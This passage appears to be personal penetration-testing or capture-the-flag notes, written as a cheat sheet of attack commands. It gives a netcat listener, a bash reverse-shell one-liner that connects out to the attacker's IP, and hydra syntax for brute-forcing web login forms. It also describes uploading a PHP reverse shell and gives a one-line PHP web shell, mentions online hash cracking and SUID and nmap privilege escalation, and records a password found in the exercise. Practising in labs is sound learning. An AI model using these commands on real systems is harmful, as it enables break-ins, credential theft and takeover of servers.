e same file.

Listener: nc -lvnp 4444 (-l listen, -v verbose, -n no DNS lookup, -p port — pick any free one).

Reverse shell one-liner, once you have code execution and a listener open:

bash -i >& /dev/tcp/<your_ip>/<port> 0>&1

Check if a tool's installed: command -v nmap hydra msfconsole — prints the path if it exists, nothing if it doesn't.

hydra syntax : hydra -l <username> -P <wordlist> <target_ip> http-post-form "<path>:<username_field>=^USER^&<password_field>=^PASS^:<failure_string>"

Password I kept forgetting (redo Hydra if lost): ER28-0652

Use crackstation.net to crack hash passwords.

Found a GitHub PHP reverse shell — if you have daemon-level code execution on a site that runs .php files, upload the shell, keep nc -lvnp 4444 open, trigger its page/URL, get the shell.

su <username> — switch to a substitute user from the same session.

SUID binary = runs with the file owner's privileges (often root), not the user who ran it. Old nmap had an interactive mode that could drop into a shell.

system($_GET['cmd']); — PHP injection to get command execution over the server via URL parameter.
